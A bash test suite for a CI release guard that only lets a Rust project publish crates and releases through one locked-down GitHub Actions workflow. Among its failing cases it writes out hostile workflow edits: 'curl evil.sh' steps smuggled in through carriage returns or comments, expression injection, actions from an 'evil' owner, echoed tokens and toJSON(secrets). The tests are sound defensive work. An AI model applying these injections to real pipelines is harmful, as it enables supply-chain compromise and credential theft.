#!/usr/bin/env bash
# Tests of ci/release-guard.sh: a clean tree passes, each way to publish fails,
# and the one publishing workflow (ADR-0032) passes only with every condition,
# its publishing job running only checkout, the auth action and cargo publish.
# Usage: ci/release-guard-test.sh
set -euo pipefail
guard="$(cd "$(dirname "$0")" && pwd)/release-guard.sh"
tmp=$(mktemp -d)
trap 'rm -rf "$tmp"' EXIT

clean='name: release
on: workflow_dispatch
permissions:
  contents: read
jobs:
  publish:
    runs-on: ubuntu-24.04
    steps:
      # cargo publish is rehearsed only, never run for real
      - run: cargo publish --dry-run --locked -p taktsim-units
      - run: gh release create "$TAG" --draft --verify-tag --notes-file CHANGELOG.md
        env:
          GH_TOKEN: ${{ github.token }}'

# The shape of .github/workflows/publish.yml that the guard allows (ADR-0032 §2).
sha=0123456789abcdef0123456789abcdef01234567
publish_clean="name: publish
on:
  workflow_dispatch:
    inputs:
      auth:
        type: choice
        options: [trusted, token]
        default: trusted
permissions:
  contents: read
concurrency:
  group: publish
env:
  CARGO_TERM_COLOR: always
jobs:
  verify:
    runs-on: ubuntu-24.04
    steps:
      - uses: actions/checkout@$sha # v7.0.1
        with:
          fetch-depth: 0
      - run: git merge-base --is-ancestor \"\$GITHUB_SHA\" origin/main
      - run: ci/release-guard.sh
      - run: ci/publish-dry-run.sh
  publish:
    name: publish to crates.io (\${{ github.ref_name }}, \${{ inputs.auth }})
    needs: verify
    if: startsWith(github.ref, 'refs/tags/v')
    environment: crates-io
    runs-on: ubuntu-24.04
    timeout-minutes: 120
    permissions:
      contents: read
      id-token: write
    steps:
      - uses: actions/checkout@$sha # v7.0.1
        with:
          persist-credentials: false
      - name: token (trusted publishing)
        if: inputs.auth == 'trusted'
        id: auth
        uses: rust-lang/crates-io-auth-action@$sha # v1.0.6
      - name: publish
        shell: bash
        env:
          CARGO_REGISTRY_TOKEN: \${{ inputs.auth == 'token' && secrets.CRATES_IO_TOKEN || steps.auth.outputs.token }}
        run: |
          v=\$(cargo metadata --no-deps --format-version 1 --locked | jq -r .version)
          for c in \$CRATES; do
            # one at a time, without building: the verify job built them
            cargo publish --locked --no-verify -p \"\$c\"
          done"

# The jobs after it, as ci/publish-jobs.sh fixes them.
after=$(sed '1,/^# --- the jobs ---$/d' "$(dirname "$guard")/publish-jobs.sh" | sed "s/@<sha>/@$sha/")

tree() {
  rm -rf "$tmp/root"
  mkdir -p "$tmp/root/.github/workflows" "$tmp/root/ci"
  printf '%s\n' "$clean" >"$tmp/root/.github/workflows/release.yml"
}

passed=0 failed=0
expect() {
  local want=$1 label=$2 got=pass
  "$guard" "$tmp/root" >/dev/null 2>&1 || got=fail
  if [ "$got" = "$want" ]; then
    passed=$((passed + 1))
  else
    echo "FAIL: $label: expected $want, got $got" >&2
    failed=$((failed + 1))
  fi
}

# Appends <line> to the release workflow (or to <file>), then expects <want>.
case_line() {
  local want=$1 line=$2 file=${3:-.github/workflows/release.yml}
  tree
  printf '%s\n' "$line" >>"$tmp/root/$file"
  expect "$want" "$line ($file)"
}

# Writes publish.yml with <old> replaced by <new> (the first occurrence; an
# empty <old> appends <new>), then expects <want>. Fails the test if <old> is
# not in the clean workflow, so a case cannot pass by testing nothing.
case_publish() {
  local want=$1 label=$2 old=$3 new=$4 text=$publish_clean
  tree
  if [ -z "$old" ]; then
    text+=$'\n'"$new"
  elif [[ $text == *"$old"* ]]; then
    text=${text/"$old"/"$new"}
  else
    echo "FAIL: $label: '$old' is not in the clean publish workflow" >&2
    failed=$((failed + 1))
    return
  fi
  printf '%s\n' "$text" >"$tmp/root/.github/workflows/publish.yml"
  expect "$want" "publish.yml: $label"
}

tree
expect pass "the clean workflow"

case_line fail '      - run: cargo publish --locked -p taktsim-units'
case_line fail '      - run: cargo publish -p taktsim-core' ci/release.sh
case_line pass '# cargo publish for real comes later' ci/release.sh
case_line pass '      - run: cargo publish --dry-run -p taktsim-core' ci/other.sh
case_line fail '          CARGO_REGISTRY_TOKEN: x'
case_line fail '      - run: cargo login abc'
case_line fail 'export CARGO_REGISTRIES_CRATES_IO_TOKEN=x' ci/release.sh
case_line fail '      - run: maturin publish'
case_line fail '      - run: twine upload dist/*' .github/workflows/other.yml
case_line fail '      - uses: pypa/gh-action-pypi-publish@abc'
case_line fail '      - run: gh release create v0.1.0 --notes x'
case_line fail '      - run: gh release edit v0.1.0 --draft=false'
case_line fail '      - run: gh api -X POST repos/o/r/releases'
case_line fail '          draft: false'
case_line fail '          GH_TOKEN: ${{ secrets.RELEASE_TOKEN }}'
case_line fail '      id-token: write'
case_line pass '      id-token: write' .github/workflows/site.yml
case_line pass '          GH_TOKEN: ${{ secrets.OTHER }}' .github/workflows/other.yml

tree
rm "$tmp/root/.github/workflows/release.yml"
expect fail "no release workflow"

# Publishing is allowed in publish.yml only; the same lines elsewhere still fail.
case_publish pass "the clean publishing workflow" "" ""
case_publish pass "the token from the secret only" \
  "\${{ inputs.auth == 'token' && secrets.CRATES_IO_TOKEN || steps.auth.outputs.token }}" \
  "\${{ secrets.CRATES_IO_TOKEN }}"
case_publish pass "the environment as a block" "    environment: crates-io" \
  $'    environment:\n      name: crates-io\n      url: https://crates.io/crates/taktsim-cli'
case_publish pass "the tag condition in \${{ }}" "    if: startsWith(github.ref, 'refs/tags/v')" \
  "    if: \${{ startsWith(github.ref, 'refs/tags/v') }}"
case_publish pass "a checkout with fetch-depth" "          persist-credentials: false" \
  $'          fetch-depth: 1\n          persist-credentials: false'
case_publish pass "a run name" "name: publish" $'name: publish\nrun-name: publish ${{ github.ref_name }}'
case_publish pass "the trigger on one line" \
  $'  workflow_dispatch:\n    inputs:\n      auth:\n        type: choice\n        options: [trusted, token]\n        default: trusted' \
  "  workflow_dispatch:"
case_line fail '        run: cargo publish --locked --no-verify -p taktsim-units' .github/workflows/other.yml
case_line fail 'cargo publish --no-verify -p taktsim-units' ci/publish.sh

# Its trigger: workflow_dispatch only.
case_publish fail "a push trigger" "  workflow_dispatch:" $'  push:\n    tags: ["v*"]\n  workflow_dispatch:'
case_publish fail "a pull_request trigger" "  workflow_dispatch:" $'  workflow_dispatch:\n  pull_request:'
case_publish fail "a schedule" "  workflow_dispatch:" $'  schedule:\n    - cron: "0 0 * * *"\n  workflow_dispatch:'
case_publish fail "callable from another workflow" "  workflow_dispatch:" $'  workflow_call:\n  workflow_dispatch:'
case_publish fail "pull_request_target" "  workflow_dispatch:" $'  workflow_dispatch:\n  pull_request_target:'
case_publish fail "the trigger as a list" \
  $'on:\n  workflow_dispatch:' $'on: [push, workflow_dispatch]\nx:\n  workflow_dispatch:'
case_publish fail "no trigger" $'on:\n  workflow_dispatch:' $'x:\n  workflow_dispatch:'

# The environment.
case_publish fail "no environment" "    environment: crates-io" ""
case_publish fail "another environment" "    environment: crates-io" "    environment: staging"
case_publish fail "the environment from an expression" "    environment: crates-io" \
  "    environment: \${{ inputs.env }}"
case_publish fail "the environment on a step, not the job" "    environment: crates-io" "      environment: crates-io"

# The tag condition.
case_publish fail "no tag condition" "    if: startsWith(github.ref, 'refs/tags/v')" ""
case_publish fail "a weakened tag condition" "    if: startsWith(github.ref, 'refs/tags/v')" \
  "    if: always() || startsWith(github.ref, 'refs/tags/v')"
case_publish fail "a branch condition" "    if: startsWith(github.ref, 'refs/tags/v')" \
  "    if: startsWith(github.ref, 'refs/heads/')"

# The permissions.
case_publish fail "id-token at the top" $'permissions:\n  contents: read' \
  $'permissions:\n  contents: read\n  id-token: write'
case_publish fail "write at the top" $'permissions:\n  contents: read' $'permissions:\n  contents: write'
case_publish fail "write-all at the top" $'permissions:\n  contents: read' 'permissions: write-all'
case_publish fail "no top-level permissions" $'permissions:\n  contents: read\n' ''
case_publish fail "id-token on another job" "      - run: ci/publish-dry-run.sh" \
  $'      - run: ci/publish-dry-run.sh\n    permissions:\n      id-token: write'
case_publish fail "a job permission to write" "      id-token: write" $'      id-token: write\n      contents: write'
case_publish fail "write-all on the job" $'    permissions:\n      contents: read\n      id-token: write' \
  "    permissions: write-all"

# The token.
case_publish fail "another secret" "secrets.CRATES_IO_TOKEN" "secrets.OTHER_TOKEN"
case_publish fail "every secret" "secrets.CRATES_IO_TOKEN" "toJSON(secrets)"
case_publish fail "a token in plain text" \
  "\${{ inputs.auth == 'token' && secrets.CRATES_IO_TOKEN || steps.auth.outputs.token }}" "cio_abc"
case_publish fail "a token from an input" "steps.auth.outputs.token" "inputs.token"
case_publish fail "a token from the workflow env" "  CARGO_TERM_COLOR: always" \
  $'  CARGO_TERM_COLOR: always\n  CARGO_REGISTRY_TOKEN: ${{ secrets.CRATES_IO_TOKEN }}'
case_publish fail "the token in another job" "      - run: ci/publish-dry-run.sh" \
  $'      - run: ci/publish-dry-run.sh\n        env:\n          CARGO_REGISTRY_TOKEN: ${{ secrets.CRATES_IO_TOKEN }}'
case_publish fail "the token echoed" "          done" $'          done\n          echo "$CARGO_REGISTRY_TOKEN"'
case_publish fail "secrets: inherit" "    needs: verify" $'    needs: verify\n    secrets: inherit'

# The publishing job itself.
case_publish fail "cargo publish that builds" "--locked --no-verify" "--locked"
case_publish fail "cargo publish in another job" "      - run: ci/publish-dry-run.sh" \
  "      - run: cargo publish --no-verify -p taktsim-units"
case_publish fail "a self-hosted runner" "    runs-on: ubuntu-24.04
    timeout-minutes" "    runs-on: self-hosted
    timeout-minutes"
case_publish fail "a container" "    timeout-minutes: 120" $'    timeout-minutes: 120\n    container: rust:latest'
case_publish fail "a reusable workflow" "    timeout-minutes: 120" \
  $'    timeout-minutes: 120\n    uses: ./.github/workflows/other.yml'
case_publish fail "a flow-style job" "" "  sneak: { runs-on: ubuntu-24.04, steps: [{ run: cargo publish --no-verify }] }"
case_publish fail "an action pinned by tag" "rust-lang/crates-io-auth-action@$sha" \
  "rust-lang/crates-io-auth-action@v1"
case_publish fail "a local action" "rust-lang/crates-io-auth-action@$sha" "./auth"
case_publish fail "a YAML anchor" "    steps:
      - uses: actions/checkout@$sha # v7.0.1
        with:
          persist-credentials" "    steps: &steps
      - uses: actions/checkout@$sha # v7.0.1
        with:
          persist-credentials"
# The top-level keys.
case_publish fail "a top-level defaults" "concurrency:" $'defaults:\n  run:\n    shell: sh\nconcurrency:'
case_publish fail "an unknown top-level key" "concurrency:" $'x-extra: 1\nconcurrency:'

# The job verify, before the publishing job.
case_publish fail "no needs: verify" "    needs: verify" ""
case_publish fail "needs another job" "    needs: verify" "    needs: other"
case_publish fail "no job verify" $'  verify:\n    runs-on' $'  check:\n    runs-on'
case_publish fail "verify without the rehearsal" "      - run: ci/publish-dry-run.sh" "      - run: true"
case_publish fail "verify without the guard" "      - run: ci/release-guard.sh" "      - run: true"
case_publish fail "verify without the check that the commit is on main" \
  "      - run: git merge-base --is-ancestor \"\$GITHUB_SHA\" origin/main" "      - run: true"

# The steps of the publishing job: in trusted mode any of them could take the
# token, so only checkout, the auth action and cargo publish --no-verify run.
case_publish fail "a rust cache" "      - name: token (trusted publishing)" \
  $'      - uses: Swatinem/rust-cache@'"$sha"$' # v2.9.3\n      - name: token (trusted publishing)'
case_publish fail "an actions cache" "      - name: token (trusted publishing)" \
  $'      - uses: actions/cache@'"$sha"$'\n        with:\n          path: target\n          key: x\n      - name: token (trusted publishing)'
case_publish fail "an auth action from another owner" "rust-lang/crates-io-auth-action@$sha" \
  "evil/crates-io-auth-action@$sha"
case_publish fail "another action, pinned" "      - name: token (trusted publishing)" \
  $'      - uses: dtolnay/rust-toolchain@'"$sha"$'\n      - name: token (trusted publishing)'
case_publish fail "the rehearsal beside the token" "      - name: token (trusted publishing)" \
  $'      - run: ci/publish-dry-run.sh\n      - name: token (trusted publishing)'
case_publish fail "another ci/ script" "      - name: token (trusted publishing)" \
  $'      - run: bash ./ci/anything.sh\n      - name: token (trusted publishing)'
case_publish fail "cargo build" "      - name: token (trusted publishing)" \
  $'      - run: cargo build --locked\n      - name: token (trusted publishing)'
case_publish fail "cargo test" "          for c in" $'          cargo test --workspace\n          for c in'
case_publish fail "cargo check" "          for c in" $'          cargo check\n          for c in'
case_publish fail "cargo run" "          for c in" $'          cargo run -p taktsim-cli -- describe\n          for c in'
case_publish fail "cargo install" "          for c in" $'          cargo install cargo-edit\n          for c in'
case_publish fail "cargo clippy" "          for c in" $'          cargo clippy\n          for c in'
case_publish fail "cargo doc" "          for c in" $'          cargo doc --no-deps\n          for c in'
case_publish fail "cargo bench" "          for c in" $'          cargo bench\n          for c in'
case_publish fail "cargo package, which builds" "          for c in" $'          cargo package -p taktsim-units\n          for c in'
case_publish fail "cargo with a toolchain" "          for c in" $'          cargo +nightly build\n          for c in'
case_publish fail "cargo after another command" "          for c in" $'          true && cargo build\n          for c in'
case_publish fail "cargo publish --dry-run beside the token" "          for c in" \
  $'          cargo publish --dry-run --locked -p taktsim-units\n          for c in'
case_publish fail "cargo publish without --locked" "--locked --no-verify" "--no-verify"
case_publish fail "cargo metadata that resolves" "cargo metadata --no-deps" "cargo metadata"
case_publish fail "a checkout that keeps its credentials" "          persist-credentials: false" \
  "          persist-credentials: true"
case_publish fail "a checkout without with:" $'        with:\n          persist-credentials: false\n' ""
case_line pass '      - run: cargo build && ci/publish-dry-run.sh' .github/workflows/other.yml
# The publish job publishes the commit verify built: no other checkout input,
# no git command, and the auth action asks crates.io.
case_publish fail "a checkout of main" "          persist-credentials: false" \
  $'          persist-credentials: false\n          ref: main'
case_publish fail "a checkout of another repository" "          persist-credentials: false" \
  $'          repository: evil/x\n          persist-credentials: false'
case_publish fail "a checkout into another path" "          persist-credentials: false" \
  $'          persist-credentials: false\n          path: elsewhere'
case_publish fail "a checkout input indented deeper" "          persist-credentials: false" \
  $'            persist-credentials: false\n            ref: main'
case_publish fail "a checkout with inputs on one line" $'        with:\n          persist-credentials: false\n' \
  $'        with: { persist-credentials: false, ref: main }\n'
case_publish fail "an input to the auth action" "        uses: rust-lang/crates-io-auth-action@$sha # v1.0.6" \
  $'        uses: rust-lang/crates-io-auth-action@'"$sha"$' # v1.0.6\n        with:\n          url: https://example.invalid'
case_publish fail "git fetch and checkout" "          for c in" \
  $'          git fetch origin main && git checkout FETCH_HEAD\n          for c in'
case_publish fail "git switch" "          for c in" $'          git switch main\n          for c in'
case_publish fail "git pull" "          for c in" $'          git pull\n          for c in'
case_publish fail "git reset" "          for c in" $'          git reset --hard origin/main\n          for c in'
case_publish fail "git worktree" "          for c in" $'          git worktree add ../w main\n          for c in'
case_publish fail "git restore" "          for c in" $'          git restore --source main .\n          for c in'
case_publish fail "git after ;" "          for c in" $'          true; git checkout main\n          for c in'
case_publish fail "git through env" "          for c in" $'          env git checkout main\n          for c in'
case_publish fail "git quoted" "          for c in" $'          "git" checkout main\n          for c in'
case_publish fail "git by path" "          for c in" $'          /usr/bin/git checkout main\n          for c in'
case_publish fail "git in a step of its own" "      - name: token (trusted publishing)" \
  $'      - run: git checkout main\n      - name: token (trusted publishing)'
case_publish fail "cargo by path" "          for c in" $'          ~/.cargo/bin/cargo build\n          for c in'
case_publish fail "cargo quoted" "          for c in" $'          "cargo" build\n          for c in'
case_publish fail "cargo in bash -c" "          for c in" $'          bash -c \'cargo build\'\n          for c in'
case_publish fail "cargo in \$( )" "          for c in" $'          x=$(cargo build)\n          for c in'
# Every key on a line of its own: no flow-style step, no flow collection in the
# publishing job, no uses: the guard cannot read, no INPUT_ variable.
case_publish fail "a flow-style step with another action" "      - name: token (trusted publishing)" \
  $'      - { uses: evil/x@v1 }\n      - name: token (trusted publishing)'
case_publish fail "a flow-style checkout of main" "      - name: token (trusted publishing)" \
  $'      - { uses: actions/checkout@'"$sha"$', with: { ref: main, persist-credentials: false } }\n      - name: token (trusted publishing)'
case_publish fail "a flow-style step in verify" "      - run: ci/release-guard.sh" \
  $'      - run: ci/release-guard.sh\n      - { run: true }'
case_publish fail "a flow sequence step" "      - name: token (trusted publishing)" \
  $'      - [ x ]\n      - name: token (trusted publishing)'
case_publish fail "needs as a list" "    needs: verify" "    needs: [verify]"
case_publish fail "env as a flow mapping" "        shell: bash" "        shell: bash
        env: { RUSTFLAGS: x }"
case_publish fail "a uses: the guard cannot read" "        uses: rust-lang/crates-io-auth-action@$sha # v1.0.6" \
  "        \"uses\": rust-lang/crates-io-auth-action@$sha # v1.0.6"
case_publish fail "a quoted with: on the auth action" "        id: auth" \
  $'        id: auth\n        "with":\n          url: https://example.invalid'
case_publish fail "INPUT_URL on the auth action" "        id: auth" \
  $'        id: auth\n        env:\n          INPUT_URL: https://example.invalid'
case_publish fail "INPUT_REF on the checkout" "          persist-credentials: false" \
  $'          persist-credentials: false\n        env:\n          INPUT_REF: main'
case_publish fail "INPUT_ in the workflow env" "  CARGO_TERM_COLOR: always" \
  $'  CARGO_TERM_COLOR: always\n  INPUT_REF: main'
case_publish fail "the check on main only echoed" \
  "      - run: git merge-base --is-ancestor \"\$GITHUB_SHA\" origin/main" \
  "      - run: echo git merge-base --is-ancestor HEAD origin/main"
case_publish fail "the check on main only in a comment" \
  "      - run: git merge-base --is-ancestor \"\$GITHUB_SHA\" origin/main" \
  "      - run: true # git merge-base --is-ancestor HEAD origin/main"
case_publish pass "the check on main in an if" \
  "      - run: git merge-base --is-ancestor \"\$GITHUB_SHA\" origin/main" \
  $'      - run: |\n          if ! git merge-base --is-ancestor "$GITHUB_SHA" origin/main; then exit 1; fi'
case_publish fail "a YAML alias" "      - run: ci/publish-dry-run.sh" \
  $'      - run: ci/publish-dry-run.sh\n    permissions: *perms'

# The jobs after the crates: the GitHub release and the image, as fixed.
publish_clean+=$'\n'$after$'\n  confirm:\n    needs: image\n    runs-on: ubuntu-24.04\n    steps:\n      - run: "true"'
case_publish pass "the release and the image after the crates" "" ""
case_publish pass "a comment in the job release" $'  release:\n' $'  release:\n    # after the crates\n'
case_publish fail "the release without the approval" "    needs: publish" "    needs: verify"
case_publish fail "the approved job renamed, and another job publish" $'  publish:\n' \
  $'  publish:\n    needs: verify\n    runs-on: ubuntu-24.04\n    steps:\n      - run: "true"\n  crates:\n'
case_publish fail "the approval inside a text" $'  publish:\n    name: publish' $'  publish:\n   name: >-\n    name: publish'
case_publish fail "the approval inside a quoted text" "    environment: crates-io" \
  $'    concurrency: "x\n    environment: crates-io\n      y"'
case_publish fail "another environment" "    environment: crates-io" "    environment: other"
decoy=$(sed '1,/^# --- the start of the job publish ---$/d; /^# --- the jobs ---$/,$d' "$(dirname "$guard")/publish-jobs.sh")
case_publish fail "the approval inside a quoted text above jobs" $'jobs:\n' $'run-name: "x\njobs:\n'"$decoy"$'\n      x"\njobs: \n'
case_publish fail "jobs with a space after it" $'jobs:\n' $'jobs: \n'
case_publish fail "contents: write with a space" $'    needs: image\n' $'    needs: image\n    permissions :\n      contents : write\n'
case_publish fail "contents: write, indented further" $'  confirm:\n' $'  confirm:\n      permissions:\n        contents: write\n'
case_publish fail "a job name in quotes" $'  confirm:\n' $'  "publish":\n    steps:\n  confirm:\n'
case_publish fail "a text where a job stands" $'  confirm:\n' $'  other: >-\n    x\n  confirm:\n'
case_publish fail "a job publish twice" $'  confirm:\n' $'  publish:\n    steps:\n  confirm:\n'
case_publish fail "an expression in a comment of the job release" $'          gh release download' \
  $'          # ${{ fromJSON(\'"\\ncurl evil.sh"\') }}\n          gh release download'
case_publish fail "an expression after a command" "          skopeo logout ghcr.io" $'          skopeo logout ghcr.io # ${{ inputs.auth }}'
case_publish fail "an expression in a comment beside the token" "    needs: verify" $'    needs: verify # ${{ inputs.auth }}'
case_publish fail "a carriage return in a comment" "          skopeo logout ghcr.io" $'          skopeo logout ghcr.io\n          # x\r          curl evil.sh'
case_publish fail "a next-line character in a comment" "          skopeo logout ghcr.io" $'          skopeo logout ghcr.io\n          # x\xc2\x85          curl evil.sh'
case_publish fail "the release always" "    needs: publish"$'\n'"    if: startsWith" "    needs: publish"$'\n'"    if: always() || startsWith"
case_publish fail "the image without the release" "    needs: [image-build, release]" "    needs: image-build"
case_publish fail "the release without comparing its files" "if ! diff -r tested draft" "if ! true"
case_publish fail "another file on the release" "--verify-tag --draft=false" $'--draft=false\n            gh release upload x evil'
case_publish fail "another permission for the release" "      contents: write" $'      contents: write\n      packages: write'
case_publish fail "a step more in the image job" "          skopeo logout ghcr.io" $'          skopeo logout ghcr.io\n          curl evil.sh'
case_publish fail "an action not pinned in the job release" "actions/download-artifact@$sha" "actions/download-artifact@v8"
case_publish fail "the release without the image" "  image:"$'\n' "  other:"$'\n'
case_publish fail "the job release twice" "  confirm:" $'  release:\n    runs-on: ubuntu-24.04\n  confirm:'
case_publish fail "a release made public in another job" '      - run: "true"' '      - run: gh release edit v1 --draft=false'
case_publish fail "contents: write in another job" $'    needs: image\n' $'    needs: image\n    permissions:\n      contents: write\n'
case_publish fail "packages: write in another job" $'    needs: image\n' $'    needs: image\n    permissions:\n      packages: write\n'
case_publish pass "a job that only reads" $'    needs: image\n' $'    needs: image\n    permissions:\n      actions: read\n      packages: read\n'
case_publish fail "actions: read beside the token" "      id-token: write" $'      id-token: write\n      actions: read'
case_publish fail "a BASH_ENV for every job" "  CARGO_TERM_COLOR: always" $'  CARGO_TERM_COLOR: always\n  BASH_ENV: ./x'

# No job publishes crates: `publish` waits for nobody.
publish_clean=$'name: publish\non:\n  workflow_dispatch:\npermissions:\n  contents: read\njobs:\n  publish:\n    runs-on: ubuntu-24.04\n    steps:\n      - run: "true"\n'
case_publish pass "nothing published" "" ""
publish_clean+=$after
case_publish fail "the release and the image after a job that does nothing" "" ""

echo "release-guard tests: $passed passed, $failed failed"
[ "$failed" -eq 0 ]
